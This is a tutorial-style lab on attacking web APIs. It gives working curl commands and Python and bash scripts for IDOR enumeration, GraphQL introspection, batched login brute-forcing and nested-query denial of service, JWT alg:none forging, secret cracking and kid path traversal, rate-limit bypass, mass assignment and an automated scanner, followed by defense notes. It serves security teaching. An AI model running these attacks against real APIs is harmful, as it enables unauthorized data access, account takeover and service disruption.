# API Hacking — Lab

## Overview

APIs drive everything — web apps, mobile apps, IoT, microservices. They're often exposed, under-documented, and full of logic flaws. All labs against your **own API endpoints**.

---

## 1. API Discovery & Reconnaissance

### Find API endpoints

```bash
# From a web app
curl -s http://target.com | grep -E "api|graphql|endpoint|/v1|/v2"

# Subdomain brute force for API subdomains
gobuster vhost -u http://target.com -w api-subdomains.txt

# Common API paths
for path in api v1 v2 rest swagger graphql openapi docs; do
    curl -s -o /dev/null -w "%{http_code} %{url_effective}\n" "http://target.com/$path"
done
```

### Swagger/OpenAPI docs

```bash
curl http://target.com/swagger.json
curl http://target.com/api-docs
curl http://target.com/v2/api-docs
curl http://target.com/openapi.json

# Parse with jq
curl -s http://target.com/swagger.json | jq '.paths | keys'
```

---

## 2. IDOR (Insecure Direct Object Reference)

The most common API bug — accessing someone else's data by changing an ID.

```bash
# Sequential IDs
curl http://api.target.com/api/users/1
curl http://api.target.com/api/users/2
curl http://api.target.com/api/users/3

# UUID enumeration (check if predictable)
curl http://api.target.com/api/orders/001
curl http://api.target.com/api/orders/002

# Change method — POST might allow access where GET doesn't
curl -X POST http://api.target.com/api/users/3

# Parameter pollution — ?id=1&id=2
curl "http://api.target.com/api/user?id=1&id=2"
```

### Automate IDOR scanning

```bash
#!/bin/bash
for id in $(seq 1 100); do
    response=$(curl -s -o /dev/null -w "%{http_code}" "http://api.target.com/api/users/$id")
    echo "User $id: $response"
done
```

---

## 3. GraphQL Introspection & Abuse

GraphQL endpoints are often exposed with introspection enabled.

### Introspection query

```bash
curl -X POST http://api.target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query": "{ __schema { types { name fields { name } } } }"}'
```

### Dump the entire schema

```bash
python3 << 'EOF'
import requests, json

query = """
{
  __schema {
    types {
      name
      fields {
        name
        args {
          name
          type {
            name
            kind
          }
        }
      }
    }
  }
}
"""

r = requests.post("http://api.target.com/graphql", json={"query": query})
print(json.dumps(r.json(), indent=2))
EOF
```

### Query batching attack (bypass rate limiting)

```bash
curl -X POST http://api.target.com/graphql \
  -H "Content-Type: application/json" \
  -d '[
    {"query": "mutation { login(username: \"admin\", password: \"admin1\") { token } }"},
    {"query": "mutation { login(username: \"admin\", password: \"admin2\") { token } }"},
    {"query": "mutation { login(username: \"admin\", password: \"admin3\") { token } }"}
  ]'
```

### Deeply nested query (DoS)

```graphql
query {
  user(id: 1) {
    posts {
      comments {
        user {
          posts {
            comments {
              user {
                name
              }
            }
          }
        }
      }
    }
  }
}
```

---

## 4. JWT Attacks

### Decode JWT

```bash
python3 << 'EOF'
import base64, json
token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
parts = token.split(".")
for i in [0, 1]:
    padded = parts[i] + "=" * (4 - len(parts[i]) % 4)
    print(json.dumps(json.loads(base64.urlsafe_b64decode(padded)), indent=2))
EOF
```

### Algorithm confusion (alg:none)

```bash
python3 << 'EOF'
import base64, json
header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=").decode()
payload = base64.urlsafe_b64encode(json.dumps({"user":"admin","iat":1234567890}).encode()).rstrip(b"=").decode()
print(f"{header}.{payload}.")
EOF
```

### Weak secret cracking

```bash
git clone https://github.com/ticarpi/jwt_tool.git
python3 jwt_tool/jwt_tool.py TOKEN -C -d /usr/share/wordlists/rockyou.txt
```

### JWK injection / kid injection

```bash
# If server trusts the jwk header, inject your own public key
python3 jwt_tool/jwt_tool.py TOKEN -X i -pk public_key.pem

# Kid injection (path traversal to use any file as key)
# Header: {"kid":"../../../etc/passwd"}
```

---

## 5. Rate Limiting Bypass

```bash
# IP rotation (X-Forwarded-For)
for i in $(seq 1 100); do
    curl -H "X-Forwarded-For: 10.0.0.$i" http://api.target.com/login
done

# Parameter pollution
curl "http://api.target.com/reset?email=admin@test.com&email=admin@real.com"

# Unicode normalization bypass
# admin@test.com vs admin@tеst.com (different 'e' character)
```

---

## 6. Mass Assignment

```bash
# Normal request
curl -X POST http://api.target.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"name":"test","email":"test@test.com"}'

# Add unexpected fields
curl -X POST http://api.target.com/api/user \
  -H "Content-Type: application/json" \
  -d '{"name":"test","email":"test@test.com","role":"admin","isAdmin":true,"balance":1000000}'
```

---

## 7. API Authentication Bypass

```bash
# Missing auth headers
curl http://api.target.com/admin/users

# Token in URL (leaked in logs)
curl "http://api.target.com/admin/users?access_token=xxx"

# Token in cookie instead of header
curl -H "Cookie: auth=xxx" http://api.target.com/admin/users

# HTTP method override
curl -X GET http://api.target.com/api/create-admin \
  -H "X-HTTP-Method-Override: POST"
```

---

## 8. Full Scanning Script

```bash
#!/bin/bash
# API security lab

TARGET=$1
if [ -z "$TARGET" ]; then
    echo "Usage: $0 TARGET_URL"
    exit 1
fi

echo "========================================="
echo "API Security Lab — $TARGET"
echo "========================================="

echo "[1] API discovery:"
for path in api v1 v2 swagger graphql rest docs openapi; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "$TARGET/$path" 2>/dev/null)
    echo "  /$path -> $code"
done

echo "[2] CORS check:"
curl -s -D - -o /dev/null -H "Origin: https://evil.com" $TARGET 2>/dev/null | grep -i "access-control"

echo "[3] JWT check:"
curl -s -D - $TARGET 2>/dev/null | grep -i "token\|jwt\|bearer\|auth"

echo "[4] Rate limit test (10 rapid requests):"
for i in $(seq 1 10); do
    code=$(curl -s -o /dev/null -w "%{http_code}" $TARGET 2>/dev/null)
    echo "  Request $i: $code"
done

echo "[5] IDOR test:"
for id in 1 2 3; do
    length=$(curl -s "$TARGET/api/users/$id" 2>/dev/null | wc -c)
    echo "  /api/users/$id -> $length bytes"
done

echo "[6] GraphQL introspection:"
intro='{"query":"{ __schema { types { name } } }"}'
curl -s -X POST "$TARGET/graphql" -H "Content-Type: application/json" -d "$intro" 2>/dev/null | head -c 200

echo "[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `curl` / `httpie` | API interaction |
| `jq` | JSON parsing |
| `jwt_tool` | JWT manipulation |
| `GraphQL Voyager` | Schema visualization |
| `Arjun` | Parameter discovery |
| `Burp Suite` / `Caido` | Intercept and modify API traffic |
| `ffuf` | Fuzzing endpoints and parameters |

---

## Defense Notes

- **Rate limit by user, not by IP** — IP rotation bypasses IP-based limits
- **GraphQL depth limiting** — prevent nested query DoS
- **Introspection disabled in production**
- **UUIDv4 or non-predictable IDs** — prevent sequential IDOR
- **JWT with strong secret** — use RS256 (asymmetric), not HS256 with weak secret
- **Validate all fields** — mass assignment protection
- **Audit all endpoints** — remove unused API endpoints
- After this lab: scan your own API with this script and see what leaks
